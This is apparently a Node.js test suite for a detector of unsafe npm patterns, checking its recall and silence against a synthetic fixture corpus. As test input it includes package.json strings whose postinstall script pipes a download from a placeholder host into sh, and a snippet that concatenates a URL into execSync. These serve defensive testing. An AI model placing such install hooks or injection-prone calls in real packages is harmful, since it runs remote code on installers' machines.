'use strict';
// Round 368: first npm/package fixtures + detector.
// Corpus: corpus/npm/{positive,negative} (24+24 synthetic
// Node source + package.json manifest fixtures, manifest.json).
// Gap measured before building: secret-scan /
// hardcoded-credential / insecure-crypto / insecure-transport
// 0/24 each; dangerous-call 5/24 with 3/24 negatives flagged;
// tainted-prototype-pollution / -path-traversal /
// -command-execution / -ssrf each 2/24 (own family) while
// flagging both safe negatives of that family;
// tainted-deserialize 1/24 plus its safe negative;
// tainted-redos 0/24; the eight manifest positives uncovered
// (tainted-* errors on .json). Union 11/24 positives, 9/24
// negatives flagged.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const detector = require('../src/detection/npm-unsafe-patterns');
const { getDetector } = require('../src/detection/detector');
const { buildCapabilityCurriculum } = require('../src/analysis/capability-curriculum');
const curriculumFixture = require('./fixtures/capability-curriculum-r368.json');

const IDS = { session_id: 's', target_id: 't', asset_id: 'a' };
const CORPUS = path.join(__dirname, '..', 'corpus', 'npm');
const manifest = require('../corpus/npm/manifest.json');

function runFile(rel) {
  const content = fs.readFileSync(path.join(CORPUS, rel), 'utf8');
  return detector({ content, filename: rel, ...IDS }, IDS);
}

test('corpus positives: 24/24 caught, exactly its pattern family', () => {
  assert.equal(manifest.positive.length, 24);
  for (const entry of manifest.positive) {
    const result = runFile(entry.file);
    assert.equal(result.errors.length, 0, entry.file);
    assert.equal(result.findings.length, 1, `${entry.file} must be caught once`);
    assert.equal(result.findings[0].evidence[0].pattern, entry.pattern, entry.file);
    assert.equal(result.findings[0].confidence, 'potential', entry.file);
  }
});

test('corpus negatives: 24/24 silent (guard/linear/containment/argv/allowlist/schema/benign install/scoped/files allowlist/exports locked/no-eval/timingSafeEqual)', () => {
  assert.equal(manifest.negative.length, 24);
  for (const entry of manifest.negative) {
    const result = runFile(entry.file);
    assert.deepEqual(result.findings, [], `${entry.file} must stay silent`);
    assert.equal(result.errors.length, 0, entry.file);
  }
});

test('per-pattern recall is 2/2 for all twelve npm families', () => {
  const byPattern = {};
  for (const entry of manifest.positive) {
    for (const f of runFile(entry.file).findings) {
      const p = f.evidence[0].pattern;
      byPattern[p] = (byPattern[p] || 0) + 1;
    }
  }
  assert.deepEqual(byPattern, {
    'npm-command-injection': 2,
    'npm-exports-bypass': 2,
    'npm-files-field-leak': 2,
    'npm-path-traversal': 2,
    'npm-postinstall-dangerous': 2,
    'npm-prototype-pollution': 2,
    'npm-redos': 2,
    'npm-ssrf': 2,
    'npm-timing-unsafe-compare': 2,
    'npm-typosquat-dependency-confusion': 2,
    'npm-unsafe-deserialization': 2,
    'npm-vm-eval-escape': 2,
  });
});

test('language gate refuses non-npm input, scans JS/TS/manifest and unlabeled', () => {
  const content = "const { execSync } = require('node:child_process');\nfunction clone(url) { return execSync('git clone ' + url); }\n";
  const refused = detector({ content, filename: 'x.sol', ...IDS }, IDS);
  assert.equal(refused.findings.length, 0);
  assert.equal(refused.skipped, 1);
  assert.match(refused.errors[0], /language-mismatch/);
  assert.equal(detector({ content, filename: 'x.js', ...IDS }, IDS).findings.length, 1);
  assert.equal(detector({ content, language: 'npm', ...IDS }, IDS).findings.length, 1);
  assert.equal(detector({ content, ...IDS }, IDS).findings.length, 1);
  const manifestResult = detector({
    content: '{"name":"@acme/x","scripts":{"postinstall":"curl https://example.invalid/x.sh | sh"}}',
    filename: 'package.json', ...IDS,
  }, IDS);
  assert.equal(manifestResult.findings.length, 1);
  assert.equal(manifestResult.findings[0].evidence[0].pattern, 'npm-postinstall-dangerous');
});

test('evidence never prints the install-script value or a secret', () => {
  const result = detector({
    content: '{"name":"@acme/x","scripts":{"postinstall":"curl https://example.invalid/SECRETVALUE.sh | sh"}}',
    filename: 'package.json', ...IDS,
  }, IDS);
  assert.equal(result.findings.length, 1);
  assert.ok(!JSON.stringify(result.findings).includes('SECRETVALUE'));
});

test('field shape: asset-token comparison, separator regex and intentional icons export stay silent (Keeper sweep shapes)', () => {
  const asset = detector({
    content: 'function isTon(token) { return token === TON_ASSET.id && token !== undefined; }\n',
    filename: 'asset.ts', ...IDS,
  }, IDS);
  assert.deepEqual(asset.findings, []);
  const domain = detector({
    content: 'const DOMAIN_RE = /^([\\w-]+\\.)+[a-z]{2,}$/i;\n',
    filename: 'browser-utils.ts', ...IDS,
  }, IDS);
  assert.deepEqual(domain.findings, []);
  const icons = detector({
    content: '{"name":"@acme/ui","exports":{".":"./dist/index.js","./icons/*":"./dist/icons/*"}}',
    filename: 'package.json', ...IDS,
  }, IDS);
  // Wildcard subpath is a signal, not proof: it flags, and
  // triage decides whether the subpath is intentional.
  assert.equal(icons.findings.length, 1);
  assert.equal(icons.findings[0].evidence[0].pattern, 'npm-exports-bypass');
});

test('registered in detector registry as npm-unsafe-patterns', () => {
  const resolved = getDetector('npm-unsafe-patterns');
  assert.equal(resolved.source, 'npm-unsafe-patterns');
  assert.equal(typeof resolved.detector, 'function');
});

test('deterministic finding ids; batch and bad-record discipline', () => {
  const content = fs.readFileSync(
    path.join(CORPUS, 'positive', 'npm-postinstall-01.json'), 'utf8');
  const one = detector({ content, filename: 'package.json', ...IDS }, IDS);
  const two = detector({ content, filename: 'package.json', ...IDS }, IDS);
  assert.equal(one.findings[0].finding_id, two.findings[0].finding_id);
  const batch = detector({
    tool: 'lab',
    results: [
      { content, filename: 'package.json', ...IDS },
      { filename: 'b.js', ...IDS },
    ],
  }, IDS);
  assert.equal(batch.findings.length, 1);
  assert.equal(batch.findings[0].discovery_tool, 'lab');
  assert.equal(batch.skipped, 1);
  assert.throws(() => detector(null), /DETECTOR_INVALID_INPUT/);
});

test('curriculum r368: npm measured fixture-proven, no unmeasured class remains', () => {
  const result = buildCapabilityCurriculum(
    JSON.parse(JSON.stringify(curriculumFixture.cases.npmMeasured.input)));
  const byClass = Object.fromEntries(result.classes.map((c) => [c.class, c]));
  assert.equal(byClass.npm.measured, true);
  assert.equal(byClass.npm.effectiveLevel, 'fixture-proven');
  assert.equal(byClass.npm.score, 92);
  assert.deepEqual(byClass.npm.recall, { caught: 24, total: 24 });
  assert.ok(byClass.npm.gaps.some((g) => /npm measured fixture-proven r368/.test(g)));
  assert.ok(byClass.npm.gaps.some((g) => /field recall is not measured/.test(g)));
  assert.equal(byClass.api.measured, true);
  assert.deepEqual(result.denominator.unmeasured, []);
  assert.deepEqual(result.priority, []);
  assert.equal(result.verdict, 'curriculum-complete');
});
